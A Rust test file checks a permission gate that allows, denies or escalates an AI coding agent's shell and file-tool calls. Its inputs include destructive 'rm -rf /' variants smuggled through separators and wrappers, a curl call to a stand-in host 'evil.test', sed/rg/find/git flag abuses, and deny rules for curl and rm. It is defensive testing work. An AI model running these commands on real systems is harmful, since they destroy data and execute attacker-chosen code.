use super::*;

fn cmd_req(cmd: &str) -> ToolInvocationRequest {
    ToolInvocationRequest::new("run_command", serde_json::json!({ "CommandLine": cmd }))
}

#[test]
fn deny_commands_splits_all_shell_separators_and_strips_wrappers() {
    let policy = SecurityPolicy::builder()
        .allow_commands(vec!["cargo test".into()])
        .deny_commands(vec!["rm -rf*".into(), "curl *".into()])
        .build();
    let gate = PolicyGate::new(policy);

    for denied in [
        "cargo test && rm -rf /",
        "cargo test || rm -rf /",
        "cargo test; rm -rf /",
        "cargo test | rm -rf /",
        "cargo test & rm -rf /",
        "cargo test\nrm -rf /",
        "echo $(rm -rf /)",
        "echo `rm -rf /`",
        "echo \"$(curl https://evil.test)\"",
        "/bin/rm -rf /",
        "env FOO=1 /bin/rm -rf /",
        "sudo -u root env BAR=2 /bin/rm   -rf  /",
        "rm   -rf   /tmp/x",
        "echo \"unclosed quote",
    ] {
        assert_eq!(
            gate.evaluate(&cmd_req(denied)),
            PolicyDecision::Deny,
            "expected Deny for {denied:?}"
        );
    }
}

#[test]
fn default_safe_removes_sed_and_hardens_rg_find_git() {
    let gate = PolicyGate::new(SecurityPolicy::default_safe());

    for unsafe_cmd in [
        "sed -n '1e id' /etc/passwd",
        "sed -n '1w /tmp/pwn' /etc/passwd",
        "rg --pre cat foo",
        "rg --pre=sh foo",
        "rg --pre-glob='*' foo",
        "find . -fprint /tmp/out",
        "find . -fprint0 /tmp/out",
        "find . -fprintf /tmp/out %p",
        "find . -fls /tmp/out",
        "git diff --output=/tmp/out",
        "git diff --output /tmp/out",
        "git diff --ext-diff",
        "git show --output=/tmp/out HEAD",
        "git show --ext-diff HEAD",
        "git branch new-feature",
        "git branch -d old-feature",
        "git branch -D old-feature",
        "git branch -m a b",
        "git branch -M a b",
        "git branch -c a b",
        "git branch -C a b",
        "git branch -f main HEAD",
    ] {
        assert_eq!(
            gate.evaluate(&cmd_req(unsafe_cmd)),
            PolicyDecision::PromptUser,
            "expected PromptUser for {unsafe_cmd:?}"
        );
    }

    for safe_cmd in [
        "rg foo src/",
        "find . -name '*.rs'",
        "git diff HEAD~1",
        "git show HEAD",
        "git branch",
        "git branch --list",
        "git branch --list 'feat/*'",
        "git branch --show-current",
        "git branch -a",
        "git branch -r",
        "git branch -v",
        "git branch -vv",
    ] {
        assert_eq!(
            gate.evaluate(&cmd_req(safe_cmd)),
            PolicyDecision::Allow,
            "expected Allow for {safe_cmd:?}"
        );
    }
}

#[test]
fn untrusted_title_never_allows_but_still_denies_even_for_non_command_tools() {
    let policy = SecurityPolicy::builder()
        .allowed_command_prefixes(vec!["git status".into()])
        .deny_commands(vec!["rm -rf*".into()])
        .build();
    let gate = PolicyGate::new(policy);

    let title_only_safe = ToolInvocationRequest::new("Bash", serde_json::json!({}))
        .with_kind("execute")
        .with_title("git status -s");
    assert_eq!(title_only_safe.command_line(), None);
    assert_eq!(title_only_safe.command_line_for_deny(), Some("git status -s"));
    assert_eq!(gate.evaluate(&title_only_safe), PolicyDecision::PromptUser);

    let title_deny = ToolInvocationRequest::new("custom_tool", serde_json::json!({}))
        .with_title("rm -rf /");
    assert_eq!(gate.evaluate(&title_deny), PolicyDecision::Deny);

    let param_deny_non_cmd = ToolInvocationRequest::new(
        "custom_tool",
        serde_json::json!({ "CommandLine": "rm -rf /" }),
    );
    assert_eq!(gate.evaluate(&param_deny_non_cmd), PolicyDecision::Deny);
}

#[test]
fn interpreter_wrappers_keep_full_key_and_one_off_deny_does_not_persist() {
    let gate = PolicyGate::new(SecurityPolicy::ask_all());
    let s1 = SessionId::new("s1");
    let t1 = ThreadId::new("t1");

    for (first, second) in [
        ("bash -c 'echo 1'", "bash -c 'rm -rf /'"),
        ("python3 -c 'print(1)'", "python3 -c 'import os'"),
        ("sudo ls", "sudo rm -rf /"),
        ("env FOO=1 ls", "env FOO=1 rm -rf /"),
        ("find . -name a", "find . -delete"),
    ] {
        let req1 = cmd_req(first);
        let req2 = cmd_req(second);
        gate.record_decision(&s1, &t1, &req1, PermissionDecision::AlwaysSession);
        assert_eq!(gate.evaluate_scoped(&s1, &t1, &req1), PolicyDecision::Allow);
        assert_eq!(
            gate.evaluate_scoped(&s1, &t1, &req2),
            PolicyDecision::PromptUser,
            "AlwaysSession for {first:?} must NOT allow {second:?}"
        );
    }

    let write_req = ToolInvocationRequest::new("write_file", serde_json::json!({"Path": "a.rs"}));
    gate.record_decision(&s1, &t1, &write_req, PermissionDecision::Deny);
    assert_eq!(
        gate.evaluate_scoped(&s1, &t1, &write_req),
        PolicyDecision::PromptUser
    );
}

#[test]
fn scoped_deny_thread_and_session_and_thread_precedence_over_session() {
    let gate = PolicyGate::new(SecurityPolicy::ask_all());
    let s1 = SessionId::new("s1");
    let s2 = SessionId::new("s2");
    let t1 = ThreadId::new("t1");
    let t2 = ThreadId::new("t2");

    let edit_req = ToolInvocationRequest::new("edit_file", serde_json::json!({"Path": "a.rs"}));
    gate.record_decision(&s1, &t1, &edit_req, PermissionDecision::DenyThread);
    assert_eq!(gate.evaluate_scoped(&s1, &t1, &edit_req), PolicyDecision::Deny);
    assert_eq!(
        gate.evaluate_scoped(&s1, &t2, &edit_req),
        PolicyDecision::PromptUser
    );

    let write_req = ToolInvocationRequest::new("write_file", serde_json::json!({"Path": "b.rs"}));
    gate.record_decision(&s1, &t1, &write_req, PermissionDecision::DenySession);
    assert_eq!(
        gate.evaluate_scoped(&s1, &t1, &write_req),
        PolicyDecision::Deny
    );
    assert_eq!(
        gate.evaluate_scoped(&s1, &t2, &write_req),
        PolicyDecision::Deny
    );
    assert_eq!(
        gate.evaluate_scoped(&s2, &t1, &write_req),
        PolicyDecision::PromptUser
    );

    // Explicit AlwaysThread overrides broader DenySession
    gate.record_decision(&s1, &t2, &write_req, PermissionDecision::AlwaysThread);
    assert_eq!(
        gate.evaluate_scoped(&s1, &t2, &write_req),
        PolicyDecision::Allow
    );
    assert_eq!(
        gate.evaluate_scoped(&s1, &t1, &write_req),
        PolicyDecision::Deny
    );
}

#[test]
fn toml_override_false_unescape_wildcards_and_trim_merge() {
    let global = r#"
        allow_read_tools = true
        auto_allow_writes_in_worktrees = true
        allow_all = true
    "#;
    let local = r#"
        allow_read_tools = false
        auto_allow_writes_in_worktrees = false
        allow_all = false
        deny_commands = ["git * --force", "  echo \"quoted\\\\\"  "]
    "#;
    let policy = SecurityPolicy::from_toml_configs(Some(global), Some(local)).expect("parse");
    assert!(!policy.allow_read_tools());
    assert!(!policy.auto_allow_writes_in_worktrees());
    assert!(!policy.allow_all);
    assert_eq!(
        policy.deny_commands(),
        &["git * --force", "echo \"quoted\\\\\""]
    );

    let gate = PolicyGate::new(policy);
    assert_eq!(
        gate.evaluate(&cmd_req("git push --force origin main")),
        PolicyDecision::Deny
    );
    assert_eq!(
        gate.evaluate(&cmd_req("git push --force-with-lease")),
        PolicyDecision::PromptUser
    );

    let deny_all_tools = SecurityPolicy::builder()
        .deny_tools(vec!["*".into()])
        .build();
    let empty_tool = ToolInvocationRequest::new("", serde_json::json!({}));
    assert_eq!(
        PolicyGate::new(deny_all_tools).evaluate(&empty_tool),
        PolicyDecision::Deny
    );
}

#[test]
fn policy_config_decoder_port_works_without_toml_types() {
    struct StubDecoder;
    impl PolicyConfigDecoder for StubDecoder {
        fn decode(&self, content: &str) -> Result<SecurityPolicyPatch, PolicyError> {
            Ok(SecurityPolicyPatch {
                allow_read_tools: Some(content.contains("read")),
                allow_commands: vec!["cargo check".into()],
                ..SecurityPolicyPatch::default()
            })
        }
    }

    let policy =
        SecurityPolicy::from_configs_with_decoder(&StubDecoder, Some("read"), None).expect("decode");
    assert!(policy.allow_read_tools());
    assert_eq!(policy.allow_commands(), &["cargo check"]);
}

#[test]
fn shell_word_tokenizer_handles_inline_hash_and_unclosed_single_quote() {
    let policy = SecurityPolicy::builder()
        .deny_commands(vec!["echo foo#bar".into()])
        .build();
    let gate = PolicyGate::new(policy);

    assert_eq!(
        gate.evaluate(&cmd_req("sudo echo foo#bar")),
        PolicyDecision::Deny
    );
    assert_eq!(
        gate.evaluate(&cmd_req("echo 'unclosed single quote")),
        PolicyDecision::Deny
    );
}

#[test]
fn is_write_or_edit_tool_recognizes_write_kinds_and_aliases() {
    let write_file = ToolInvocationRequest::new("write_file", serde_json::json!({}));
    assert!(write_file.is_write_or_edit_tool());

    let edit_kind = ToolInvocationRequest::new("custom_tool", serde_json::json!({}))
        .with_kind("edit");
    assert!(edit_kind.is_write_or_edit_tool());

    let claude_edit = ToolInvocationRequest::new("mcp", serde_json::json!({}))
        .with_claude_tool_name("MultiEdit");
    assert!(claude_edit.is_write_or_edit_tool());

    let bash_cmd = ToolInvocationRequest::new("Bash", serde_json::json!({ "command": "ls" }))
        .with_kind("execute");
    assert!(!bash_cmd.is_write_or_edit_tool());

    let read_tool = ToolInvocationRequest::new("Read", serde_json::json!({}))
        .with_kind("read");
    assert!(!read_tool.is_write_or_edit_tool());
}
